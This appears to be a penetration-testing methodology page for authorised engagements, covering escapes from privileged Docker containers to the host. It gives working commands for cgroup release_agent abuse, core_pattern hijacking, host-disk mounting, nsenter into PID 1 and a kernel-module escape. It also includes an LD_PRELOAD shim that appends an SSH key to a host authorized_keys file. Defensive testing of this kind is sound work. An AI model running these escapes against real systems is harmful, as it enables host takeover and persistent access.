
# Containers Docker Privileged Escape — Capability Abuse and Kernel/Runtime Bugs

Operator-provisioned tools used here: check `command -v nsenter capsh insmod`.
If a required tool is missing, hand back its exact prerequisite; workers do not install it
(`rules/core.md` §5). Other available branches may continue without claiming the missing coverage.

Scope/ROE and severity caveats: see `containers-methodology`. This page
assumes code execution inside a privileged or capability-rich container. Run `references/docker-fingerprint.md` Step 0 first to read what the container was launched with. A confirmed escape reaches the host outright — host-level severity, not container-scoped.

## Privileged containers & capability abuse

Both techniques below need `--privileged`, or at minimum `--cap-add=SYS_ADMIN --security-opt apparmor=unconfined`: check what the container was launched with (`references/docker-fingerprint.md` Step 0).

**cgroup v1 `release_agent` abuse (`CAP_SYS_ADMIN`; v1 or hybrid hierarchy only).** The technique needs a writable v1 controller hierarchy. On a pure cgroup v2 host (`stat -fc %T /sys/fs/cgroup` prints `cgroup2fs`) there is no `release_agent`, so the commands fail at the `mount -t cgroup` or `release_agent` step — record "primitive absent on this host", not "container secure". Mainstream distributions default to v2 (verify per host). CVE-2022-0492 let the v1 route work *without* full privilege on unpatched kernels: version-gate it in `references/runtime-escape-advisories.md`. Mount a cgroup
controller, register a `release_agent` script pointing at a host path,
then trigger a release notification so the host's cgroup subsystem
executes that script on the *host* side of the boundary:

```bash
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
printf '#!/bin/sh\nps aux > %s/output\n' "$host_path" > /cmd
chmod a+x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"   # triggers release_agent execution on the host
```

**Coredump / `core_pattern` hijacking.** With write access to
`/proc/sys/kernel/core_pattern` (implied by the same privilege level),
point the host's coredump handler at an attacker-controlled binary
reachable from both container and host (the container's overlayfs
`upperdir`, found via `mount`), then crash a program to trigger
execution:

```bash
mount | head -n1   # read the overlay upperdir path
cp /tmp/payload /payload_in_upperdir_path
echo "|/host/path/to/upperdir/payload" > /proc/sys/kernel/core_pattern
# any crashing process now executes the payload on the host side
```

**Privileged-container paths that do not depend on the cgroup version** (full `CapEff`, `/dev` populated — the container is privileged, so these work on v1 and v2 hosts):

```bash
# host disk: name the root device first, then mount it (read, then write a canary)
lsblk -o NAME,SIZE,TYPE,MOUNTPOINT 2>/dev/null || fdisk -l 2>/dev/null | grep '^Disk /dev'
mkdir -p /mnt/host && mount /dev/<root-partition> /mnt/host && ls /mnt/host/etc | head
# hostPID + privileged: enter PID 1's namespaces (Kubernetes: hostPID: true; Docker: --pid=host)
nsenter --target 1 --mount --uts --ipc --net --pid -- id
```

Each is host-level: on an engagement host the proof is one canary file under the host root (removed afterwards, `record_cleanup`) or `id` in PID 1's namespaces, not a persistent change.

deepce drives the privileged escape itself: `--exploit PRIVILEGED`.

## A writable host mount, and preload into a higher-privileged context

Both are vectors `references/docker-fingerprint.md` reads; neither needs a privileged container.

**A host directory bind-mounted read-write.** Root in the container writes there as host uid 0, whatever the host path is: an
`authorized_keys` into a mounted home gives a host login as its owner, and a root-owned setuid copy of a
shell placed there gives host root once a host session on a filesystem mounted without `nosuid` runs
it. A sandboxed service account (systemd `ProtectHome`, `NoNewPrivileges`) cannot run it: use the login
the planted key gave. A mounted `/etc`, cron or unit directory is the same primitive. Register each file with
`record_fixture` before you plant it.

**`LD_PRELOAD` into a higher-priv in-container context.** Inject a `.so` into a more-privileged
process or image, **but only if that entrypoint is dynamically linked.** A **static** binary (a
typical Go entrypoint) ignores `LD_PRELOAD` entirely — confirm with `file`/`ldd` before relying
on it.

## Container escape via kernel/runtime bugs

The versioned n-days — runc Leaky Vessels (CVE-2024-21626), the November 2025 runc set, BuildKit, NVIDIA Container Toolkit hooks, CRI-O, Docker Engine AuthZ, and the kernel LPEs a container can reach because it shares the kernel — are in `references/runtime-escape-advisories.md` with their
affected ranges, preconditions and the version-check procedure. Check the runtime and kernel versions there before choosing among the paragraphs below; a primitive older than the host's patch level is a dead end.

**runC binary overwrite (CVE-2019-5736) — historic, version-gated.** runc through 1.0-rc6 (Docker before 18.09.2). A malicious container image — or write access via `docker exec` into a container you already control — can overwrite the host's `runc` binary from inside the container (runc briefly re-executes itself against a container-controlled file descriptor). The next `docker exec`/`docker run` on the *host* runs the attacker's payload as root. [twistlock/RunC-CVE-2019-5736](https://github.com/twistlock/RunC-CVE-2019-5736) packages the exploit. Confirm `runc --version` first.

**Device-file passing.** [FSecureLABS/fdpasser](https://github.com/FSecureLABS/fdpasser) smuggles a host file descriptor across the container boundary via Unix-domain-socket SCM_RIGHTS — send a descriptor for a sensitive host path (e.g. `/etc/shadow`) from inside the container, receive and reopen it from a host process, and the container process gains a writable handle to a host file it was never namespaced to see.

**Kernel module loading.** A privileged container shares the host kernel (no VM boundary), so `insmod` (or `init_module()` directly, when `kmod` isn't installed) loads a module into the *host* kernel from inside the container. [xcellerator's privileged-container-escaping module](https://github.com/xcellerator/linux_kernel_hacking/tree/master/3_RootkitTechniques/3.8_privileged_container_escaping) exposes `/proc/escape` (executes anything written to it via `call_usermodehelper()`) and `/proc/output` (returns the result) — `echo "cat /etc/passwd" > /proc/escape` then `cat /proc/output` runs arbitrary commands on the host with no syscall hooking.

**Host-side launch hooks (OCI prestart/createContainer) — CVE-2025-23266 "NVIDIAScape".** Some
runtimes invoke **helper programs on the host, as
root**, during container *creation* — OCI `prestart`/`createContainer` hooks and vendor shims. If
such a hook inherits the container's environment unsanitized, the container controls what runs as
root on the host. The NVIDIA Container Toolkit's `enable-cuda-compat` createContainer hook (fired
for any `--runtime=nvidia` / GPU container) inherited the container's **`LD_PRELOAD`**
unsanitized — set `LD_PRELOAD` to a container-reachable `.so`, have a GPU container launch, and the
hook loads your library as **root on the host**:

```bash
# in the container, or in a job spec the platform will launch with --runtime=nvidia:
export LD_PRELOAD=/path/reachable/from/host/shim.so   # e.g. the container's overlay upperdir
# shim.so's constructor runs host-side as root when the GPU container is created:
#   __attribute__((constructor)) void x(){ system("echo 'ssh-ed25519 …' >> /host/home/ubuntu/.ssh/authorized_keys"); }
```

Trigger is **any GPU job launch** — yours *or* a scheduled pipeline's — so you need only seed the env/`.so` a launched GPU container will carry (pairs with a model-poisoning foothold that can write a GPU job spec: `llm-testing-supply-chain`). Fix: patched `nvidia-container-toolkit` (env allowlisting). The **class**: "a host-side helper runs during container launch and may inherit container-controlled input (env, argv, mounted config)"; version-check the toolkit/hooks the way you would runC.

## The image's own data, read by host code

**Assumption:** an image's config and filesystem are inert until the container runs, and then confined. Before and around the run, host code reads them as instructions or paths: containerd's CRI plugin copied an image's `LABEL`s to the container unchecked, and a host plugin that acts on container labels can then run a command as root; runc follows a `/dev` that is a symlink and removes a `ptmx` or creates a fixed set of symlinks in a host directory (limited harm, Podman and containerd, not Docker); a restore takes user, capabilities, `no_new_privs` and seccomp from the checkpoint, not from the destination pod's security context.

**Signal:** images or checkpoint archives from a less trusted party than the node (CI builds, tenant registries); runtime plugins enabled (`ctr plugins ls`).

**Test:** read-only on the host: the runtime's version and plugins, and the labels of the images it runs (`ctr -n k8s.io images ls` shows image labels, `crictl inspecti <image>` the config). A crafted image is run only on an owned VM of the same version, with an inert command and a canary path.

**Proof:** the canary file or process appears on the host.

**Not it:** no plugin acts on container labels; restore through `CreateContainer` is off (the default since containerd 2.2.7 and 2.3.4, gone in 2.4.0); only signed or first-party images can be pulled; the fixed runtime.

**Siblings:** OCI hooks above; BuildKit mounts; any scanner or builder that unpacks an image on the host.

## Next steps

- A fingerprinted runtime/engine/kernel version (runC, containerd, BuildKit, Docker Engine, NVIDIA toolkit, CRI-O) whose advisories decide an escape → `references/runtime-escape-advisories.md` (version table, preconditions, applicability verdicts); the handler spawns a `cve` helper (`skill="cve-research"`) with that exact version and where it was read; other roles hand it back. No applicable CVE closes that version's CVE branch only.
